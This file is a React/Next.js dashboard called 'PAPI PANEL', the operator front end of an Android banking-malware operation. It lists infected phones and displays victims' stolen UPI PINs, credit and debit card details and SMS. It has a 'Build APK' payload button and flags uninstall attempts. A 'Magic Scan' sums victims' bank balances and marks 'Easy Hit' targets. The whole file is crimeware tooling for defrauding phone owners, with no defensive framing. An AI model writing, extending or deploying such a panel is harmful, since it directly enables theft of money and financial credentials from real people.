import { useState, useEffect } from 'react';
import { useRouter } from 'next/router';
import toast from 'react-hot-toast';

interface Device {
  id: string;
  phone: string;
  battery: string;
  is_online: boolean;
  model: string;
  network: string;
  sms_count: number;
  locked: boolean;
  folder: string;
  upi_pin: string;
  cc_details: string;
  debit_card: string;
  notes: string;
  uninstall_detected: boolean;
}

export default function Dashboard() {
  const router = useRouter();
  const [devices, setDevices] = useState<Device[]>([]);
  const [loading, setLoading] = useState(true);
  const [activeTab, setActiveTab] = useState('home');
  const [searchQuery, setSearchQuery] = useState('');
  const [filterOnline, setFilterOnline] = useState<'all' | 'online' | 'offline'>('all');
  const [magicScanRunning, setMagicScanRunning] = useState(false);
  const [scanResults, setScanResults] = useState<any[]>([]);

  useEffect(() => {
    const token = localStorage.getItem('papi_token');
    if (!token) {
      router.replace('/login');
      return;
    }
    loadDevices(token);
  }, [router]);

  const loadDevices = async (token: string) => {
    try {
      const res = await fetch('/api/devices', {
        headers: { Authorization: `Bearer ${token}` },
      });
      const data = await res.json();
      setDevices(data.devices || []);
    } catch (error) {
      toast.error('Failed to load devices');
    } finally {
      setLoading(false);
    }
  };

  const handleLogout = () => {
    localStorage.removeItem('papi_token');
    router.replace('/login');
  };

  const runMagicScan = async () => {
    setMagicScanRunning(true);
    setScanResults([]);
    toast.success('🔥 Magic Scan started!');
    try {
      const token = localStorage.getItem('papi_token');
      const res = await fetch('/api/scan', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` },
      });
      const data = await res.json();
      setScanResults(data.results || []);
      toast.success(`✅ Scan complete! ${data.totalRecords} records, ₹${data.totalBalance}`);
    } catch (error) {
      toast.error('Scan failed');
    } finally {
      setMagicScanRunning(false);
    }
  };

  const filteredDevices = devices.filter(device => {
    if (device.locked) return false;
    if (filterOnline === 'online' && !device.is_online) return false;
    if (filterOnline === 'offline' && device.is_online) return false;
    if (searchQuery && !device.phone.includes(searchQuery) && !device.id.includes(searchQuery)) return false;
    return true;
  });

  const onlineCount = devices.filter(d => d.is_online).length;
  const offlineCount = devices.length - onlineCount;
  const totalBalance = scanResults.reduce((sum, r) => sum + (r.balance || 0), 0);

  return (
    <div style={{ minHeight: '100vh', background: '#0A0F0D', color: '#fff', fontFamily: 'system-ui, sans-serif', paddingBottom: '80px' }}>
      {/* Top Bar */}
      <div style={{ background: '#0F1410', padding: '12px 15px', display: 'flex', alignItems: 'center', gap: '10px', borderBottom: '1px solid #1a2f1a' }}>
        <h2 style={{ margin: 0, color: '#00FF41', fontSize: '18px' }}>PAPI PANEL</h2>
        <div style={{ marginLeft: 'auto', padding: '6px 12px', background: '#1a2f1a', borderRadius: '20px', fontSize: '11px', color: '#00FF41' }}>
          ● Connected
        </div>
        <button onClick={handleLogout} style={{ padding: '6px 12px', background: '#FF4081', color: '#fff', border: 'none', borderRadius: '15px', fontSize: '12px', cursor: 'pointer' }}>
          Logout
        </button>
      </div>

      {/* Content */}
      <div style={{ padding: '20px 15px' }}>
        {loading ? (
          <p style={{ textAlign: 'center', color: '#888', padding: '40px' }}>Loading...</p>
        ) : (
          <>
            {/* Stats */}
            <div style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '16px', padding: '20px', marginBottom: '15px' }}>
              <p style={{ margin: 0, color: '#888', fontSize: '14px' }}>😞 This is not a normal panel</p>
              <h2 style={{ margin: '5px 0 0', color: '#00FF41', fontSize: '32px' }}>{devices.length} Total Devices</h2>
              <p style={{ margin: '5px 0 0', color: '#888', fontSize: '12px' }}>😂 Best & Non-Crackable Payload | E2E Encrypted</p>
            </div>

            <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: '12px', marginBottom: '20px' }}>
              <div style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '16px', padding: '16px' }}>
                <p style={{ margin: 0, color: '#888', fontSize: '12px' }}>💸 Paisa 😳</p>
                <h3 style={{ margin: '5px 0 0', color: '#00FF41', fontSize: '24px' }}>{onlineCount}</h3>
              </div>
              <div style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '16px', padding: '16px' }}>
                <p style={{ margin: 0, color: '#888', fontSize: '12px' }}>💩 Tati 💩</p>
                <h3 style={{ margin: '5px 0 0', color: '#FF4081', fontSize: '24px' }}>{offlineCount}</h3>
              </div>
            </div>

            {/* Quick Actions */}
            <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr 1fr', gap: '12px', marginBottom: '20px' }}>
              <div onClick={() => router.push('/build')} style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '16px', padding: '16px', cursor: 'pointer', textAlign: 'center' }}>
                <div style={{ fontSize: '24px', marginBottom: '5px' }}>🔪</div>
                <p style={{ margin: 0, fontSize: '12px', fontWeight: 'bold', color: '#00FF41' }}>Build APK</p>
              </div>
              <div onClick={runMagicScan} style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '16px', padding: '16px', cursor: 'pointer', textAlign: 'center' }}>
                <div style={{ fontSize: '24px', marginBottom: '5px' }}>😧</div>
                <p style={{ margin: 0, fontSize: '12px', fontWeight: 'bold', color: '#00FF41' }}>{magicScanRunning ? 'Scanning...' : 'Magic Scan'}</p>
              </div>
              <div onClick={() => setActiveTab('sms')} style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '16px', padding: '16px', cursor: 'pointer', textAlign: 'center' }}>
                <div style={{ fontSize: '24px', marginBottom: '5px' }}>👎</div>
                <p style={{ margin: 0, fontSize: '12px', fontWeight: 'bold', color: '#00FF41' }}>All SMS</p>
              </div>
            </div>

            {/* Filters */}
            <div style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '16px', padding: '15px', marginBottom: '15px' }}>
              <input
                type="text"
                placeholder="🔍 Search phone / ID"
                value={searchQuery}
                onChange={(e) => setSearchQuery(e.target.value)}
                style={{ width: '100%', padding: '10px', borderRadius: '8px', border: '1px solid #1a2f1a', background: '#0A0F0D', color: '#fff', marginBottom: '10px', boxSizing: 'border-box' }}
              />
              <div style={{ display: 'flex', gap: '10px' }}>
                <button onClick={() => setFilterOnline('all')} style={{ flex: 1, padding: '8px', background: filterOnline === 'all' ? '#00FF41' : 'transparent', color: filterOnline === 'all' ? '#000' : '#fff', border: '1px solid #1a2f1a', borderRadius: '8px', cursor: 'pointer', fontSize: '12px' }}>All</button>
                <button onClick={() => setFilterOnline('online')} style={{ flex: 1, padding: '8px', background: filterOnline === 'online' ? '#00FF41' : 'transparent', color: filterOnline === 'online' ? '#000' : '#fff', border: '1px solid #1a2f1a', borderRadius: '8px', cursor: 'pointer', fontSize: '12px' }}>Online</button>
                <button onClick={() => setFilterOnline('offline')} style={{ flex: 1, padding: '8px', background: filterOnline === 'offline' ? '#00FF41' : 'transparent', color: filterOnline === 'offline' ? '#000' : '#fff', border: '1px solid #1a2f1a', borderRadius: '8px', cursor: 'pointer', fontSize: '12px' }}>Offline</button>
              </div>
            </div>

            {/* Devices List */}
            <h3 style={{ color: '#00FF41', marginBottom: '10px' }}>👍 Devices ({filteredDevices.length})</h3>
            {filteredDevices.map(device => (
              <div key={device.id} style={{ background: '#0F1410', border: '1px solid #1a2f1a', borderRadius: '12px', padding: '15px', marginBottom: '10px' }}>
                <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                  <div>
                    <div style={{ display: 'flex', alignItems: 'center', gap: '8px', marginBottom: '5px' }}>
                      <span style={{ background: device.is_online ? '#00FF41' : '#FF4081', color: '#000', padding: '2px 8px', borderRadius: '10px', fontSize: '10px', fontWeight: 'bold' }}>
                        {device.is_online ? 'ONLINE' : 'OFFLINE'}
                      </span>
                      <span style={{ fontWeight: 'bold' }}>{device.phone}</span>
                    </div>
                    <p style={{ margin: 0, color: '#888', fontSize: '12px' }}>{device.model} • {device.network} • 🔋{device.battery}</p>
                    {device.upi_pin && <p style={{ margin: '5px 0 0', color: '#FFD700', fontSize: '11px' }}>🔒 UPI: {device.upi_pin}</p>}
                    {device.cc_details && <p style={{ margin: '5px 0 0', color: '#FFD700', fontSize: '11px' }}>💳 CC: {device.cc_details}</p>}
                    {device.notes && <p style={{ margin: '5px 0 0', color: '#888', fontSize: '11px' }}>📝 {device.notes}</p>}
                  </div>
                </div>
              </div>
            ))}

            {/* Scan Results */}
            {scanResults.length > 0 && (
              <div style={{ background: '#0F1410', border: '1px solid #00FF41', borderRadius: '16px', padding: '15px', marginTop: '15px' }}>
                <h3 style={{ color: '#00FF41', margin: '0 0 10px' }}>😧 Magic Scan Results ({scanResults.length})</h3>
                <p style={{ color: '#00FF41', fontSize: '18px', fontWeight: 'bold', margin: '0 0 10px' }}>Total Balance: ₹{totalBalance.toLocaleString()}</p>
                {scanResults.map((result, idx) => (
                  <div key={idx} style={{ borderBottom: '1px solid #1a2f1a', padding: '10px 0' }}>
                    <p style={{ margin: 0, fontSize: '12px' }}>
                      <span style={{ color: '#00FF41' }}>{result.phone}</span> | {result.bank} | ₹{result.balance}
                      {result.easyHit && <span style={{ color: '#00FF41', marginLeft: '5px' }}>✅ Easy Hit</span>}
                    </p>
                  </div>
                ))}
              </div>
            )}
          </>
        )}
      </div>

      {/* Bottom Nav */}
      <div style={{ position: 'fixed', bottom: 0, left: 0, right: 0, background: '#0F1410', borderTop: '1px solid #1a2f1a', display: 'flex', justifyContent: 'space-around', padding: '10px 0' }}>
        {[
          { id: 'home', icon: '🏠', label: 'Home' },
          { id: 'devices', icon: '📱', label: 'Devices' },
          { id: 'sms', icon: '💬', label: 'SMS' },
          { id: 'scan', icon: '😧', label: 'Scan' },
          { id: 'settings', icon: '⚙️', label: 'Settings' },
        ].map(tab => (
          <button
            key={tab.id}
            onClick={() => setActiveTab(tab.id)}
            style={{ background: 'none', border: 'none', color: activeTab === tab.id ? '#00FF41' : '#888', fontSize: '10px', cursor: 'pointer', display: 'flex', flexDirection: 'column', alignItems: 'center' }}
          >
            <span style={{ fontSize: '18px' }}>{tab.icon}</span>
            {tab.label}
          </button>
        ))}
      </div>
    </div>
  );
}
